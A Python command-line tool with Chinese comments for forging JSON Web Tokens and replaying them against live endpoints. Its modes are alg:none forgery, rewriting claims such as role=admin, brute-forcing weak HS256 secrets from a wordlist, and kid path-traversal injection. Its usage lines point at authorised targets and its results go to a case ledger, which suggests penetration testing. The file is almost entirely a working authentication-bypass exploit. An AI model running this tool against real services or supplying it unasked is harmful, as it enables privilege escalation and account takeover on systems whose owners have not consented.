#!/usr/bin/env python3
"""JWT 伪造探针 — alg:none / 弱 HS256 爆破 / claim 改写 / kid 注入。

纯 stdlib（hmac/base64/json）。不发破坏性请求，只重放一枚伪造 token 到验证端点。

用法:
  python3 tools/ops/jwt_forge_probe.py none  --token '<JWT>' --url https://授权/api/user/info --case <案>
  python3 tools/ops/jwt_forge_probe.py claim --token '<JWT>' --url https://授权/api/me --set role=admin
  python3 tools/ops/jwt_forge_probe.py crack --token '<JWT>' --wordlist /root/wordlists/jwt.txt
  python3 tools/ops/jwt_forge_probe.py kid   --token '<JWT>' --url https://授权/api/me --kid '../../dev/null'
  python3 tools/ops/jwt_forge_probe.py inspect --token '<JWT>'
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import time
import urllib.error
import urllib.request

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

COMMON_SECRETS = ['secret', 'secretkey', 'jwt', 'jwtsecret', 'changeme', 'password',
                  '123456', 'admin', 'key', 'test', 'dev', 'your-256-bit-secret',
                  'HS256', 'hmac', 'token', 'api', 'local', 'default', 'jwt_key',
                  'super_secret', 'mysecret', 'private', 'signature', 'null', '']


def b64d(s: str) -> bytes:
    s = s.strip()
    s += '=' * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def b64e(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()


def split(tok: str) -> tuple[dict, dict, str]:
    parts = tok.strip().split('.')
    if len(parts) != 3:
        raise SystemExit('[jwt] token 不是三段（header.payload.sig）')
    return (json.loads(b64d(parts[0])), json.loads(b64d(parts[1])), parts[2])


def build(hdr: dict, pay: dict, secret: bytes | None = None, sig_override: str | None = None) -> str:
    h = b64e(json.dumps(hdr, separators=(',', ':')).encode())
    p = b64e(json.dumps(pay, separators=(',', ':')).encode())
    if sig_override is not None:
        return '%s.%s.%s' % (h, p, sig_override)
    body = ('%s.%s' % (h, p)).encode()
    if secret is None:
        return '%s.%s.' % (h, p)
    sig = hmac.new(secret, body, hashlib.sha256).digest()
    return '%s.%s.%s' % (h, p, b64e(sig))


def replay(url: str, token: str, timeout: float = 10.0, header_name: str = 'Authorization',
           prefix: str = 'Bearer ') -> tuple[int, str]:
    val = token if prefix == '' else prefix + token
    req = urllib.request.Request(url, headers={'User-Agent': UA, header_name: val})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4096).decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, (e.read(4096).decode('utf-8', 'replace') if e.fp else '')
    except Exception as e:  # noqa: BLE001
        return 0, str(e)[:300]


def write_case(case_dir: str, row: dict) -> None:
    os.makedirs(case_dir, exist_ok=True)
    with open(os.path.join(case_dir, 'ledger.jsonl'), 'a', encoding='utf-8') as f:
        f.write(json.dumps({'type': 'evidence', 'ts': int(time.time()), **row}, ensure_ascii=False) + '\n')


def cmd_inspect(a) -> int:
    h, p, s = split(a.token)
    print('[jwt] header : %s' % json.dumps(h, ensure_ascii=False))
    print('[jwt] payload: %s' % json.dumps(p, ensure_ascii=False))
    print('[jwt] sig len: %d   alg=%s' % (len(s), h.get('alg')))
    for k in ('exp', 'iat', 'nbf'):
        if k in p:
            try:
                print('       %s = %s (%s)' % (k, p[k], time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime(int(p[k])))))
            except Exception:  # noqa: BLE001
                pass
    return 0


def cmd_none(a) -> int:
    h, p, _ = split(a.token)
    h2 = dict(h)
    h2['alg'] = 'none'
    tok = build(h2, p, sig_override='')
    print('[jwt] alg:none token = %s' % tok)
    if a.dry_run or not a.url:
        print('[jwt] 未给 --url，只输出 token（--dry-run 或缺失 URL）')
        return 0
    code, body = replay(a.url, tok, a.timeout, a.header, a.prefix)
    ok = code in (200, 201, 202, 204)
    print('[jwt] 重放 %s → %d  %s' % (a.url, code, '*** 通过 ***' if ok else '被拒'))
    print('       %s' % body[:300].replace('\n', ' '))
    if a.case:
        write_case(a.case, {'kind': 'jwt_none', 'status': code, 'accepted': ok,
                            'url': a.url, 'token': tok, 'excerpt': body[:300]})
    return 0 if ok else 1


def cmd_claim(a) -> int:
    h, p, _ = split(a.token)
    p2 = dict(p)
    for kv in a.set or []:
        if '=' not in kv:
            continue
        k, v = kv.split('=', 1)
        try:
            p2[k] = json.loads(v)
        except Exception:  # noqa: BLE001
            p2[k] = v
    print('[jwt] 改动: %s' % json.dumps(p2, ensure_ascii=False)[:300])

    results: list[tuple[str, str, int, str]] = []

    def _probe(tok: str) -> tuple[int, str]:
        return replay(a.url, tok, a.timeout, a.header, a.prefix) if a.url else (0, '')

    # 1) 原签名保留（很多实现只验签名不验内容 → 直接过）
    tok_keep = build(h, p2, sig_override=a.token.split('.')[2])
    c, b = _probe(tok_keep)
    results.append(('原签名保留', tok_keep, c, b))
    # 2) alg:none
    h2 = dict(h)
    h2['alg'] = 'none'
    tok_none = build(h2, p2, sig_override='')
    c, b = _probe(tok_none)
    results.append(('alg:none', tok_none, c, b))
    # 3) 弱密钥重签
    for sec in COMMON_SECRETS[:10]:
        tok = build(h, p2, secret=sec.encode())
        code, body = replay(a.url, tok, a.timeout, a.header, a.prefix) if a.url else (0, '')
        results.append(('HS256 key=%r' % sec, tok, code, body))
        if code in (200, 201, 204):
            break

    good = [r for r in results if r[2] in (200, 201, 202, 204)]
    for name, tok, code, body in results:
        print('  %-22s → %3d  %s' % (name, code, (body[:80].replace('\n', ' ') if code else '')))
    print()
    print('[jwt] 通过 %d / %d' % (len(good), len(results)))
    if a.case:
        for name, tok, code, body in results:
            write_case(a.case, {'kind': 'jwt_claim', 'variant': name, 'status': code,
                                'accepted': code in (200, 201, 202, 204), 'url': a.url,
                                'token': tok, 'claims': p2, 'excerpt': body[:200]})
    return 0 if good else 1


def cmd_crack(a) -> int:
    h, p, sig = split(a.token)
    body = ('%s.%s' % (a.token.split('.')[0], a.token.split('.')[1])).encode()
    target = b64d(sig)
    cands = list(COMMON_SECRETS)
    if a.wordlist and os.path.exists(a.wordlist):
        with open(a.wordlist, encoding='utf-8', errors='ignore') as f:
            cands.extend(x.rstrip('\n') for x in f if x.strip())
    print('[jwt] 试 %d 个候选' % len(cands))
    for i, s in enumerate(cands):
        if hmac.compare_digest(hmac.new(s.encode(), body, hashlib.sha256).digest(), target):
            print('[jwt] *** 命中密钥: %r *** (第 %d 个)' % (s, i + 1))
            if a.case:
                write_case(a.case, {'kind': 'jwt_crack', 'secret': s, 'alg': h.get('alg')})
            return 0
    print('[jwt] 未命中（%d 个候选全试完）' % len(cands))
    return 1


def cmd_kid(a) -> int:
    h, p, _ = split(a.token)
    h2 = dict(h)
    h2['alg'] = 'HS256'
    h2['kid'] = a.kid
    for sec in ('', 'null', 'secret'):
        tok = build(h2, p, secret=sec.encode())
        code, body = replay(a.url, tok, a.timeout, a.header, a.prefix) if a.url else (0, '')
        print('  kid=%-24s key=%-8r → %3d  %s' % (a.kid[:24], sec, code, body[:80].replace('\n', ' ')))
        if code in (200, 201, 204):
            if a.case:
                write_case(a.case, {'kind': 'jwt_kid', 'kid': a.kid, 'secret': sec,
                                    'status': code, 'url': a.url, 'token': tok})
            return 0
    return 1


def main() -> int:
    ap = argparse.ArgumentParser(description='JWT 伪造探针')
    sub = ap.add_subparsers(dest='cmd', required=True)

    def common(p):
        p.add_argument('--token', required=True)
        p.add_argument('--url', help='验证端点，重放伪造 token')
        p.add_argument('--header', default='Authorization', help='默认 Authorization')
        p.add_argument('--prefix', default='Bearer ', help='token 前缀，默认 "Bearer "，空串=裸 token')
        p.add_argument('--timeout', type=float, default=10.0)
        p.add_argument('--case', help='案卷目录')
        p.add_argument('--dry-run', action='store_true')

    p = sub.add_parser('inspect', help='解码 header/payload')
    common(p); p.set_defaults(func=cmd_inspect)
    p = sub.add_parser('none', help='alg:none 伪造 + 重放')
    common(p); p.set_defaults(func=cmd_none)
    p = sub.add_parser('claim', help='改 claim 后重放（原签名/none/弱密钥三种）')
    common(p)
    p.add_argument('--set', action='append', default=[], help='k=v，可多次，如 --set role=admin')
    p.set_defaults(func=cmd_claim)
    p = sub.add_parser('crack', help='弱 HS256 密钥爆破')
    common(p)
    p.add_argument('--wordlist')
    p.set_defaults(func=cmd_crack)
    p = sub.add_parser('kid', help='kid 注入（路径穿越/空密钥）')
    common(p)
    p.add_argument('--kid', default='../../../../dev/null')
    p.set_defaults(func=cmd_kid)

    a = ap.parse_args()
    return a.func(a)


if __name__ == '__main__':
    raise SystemExit(main())
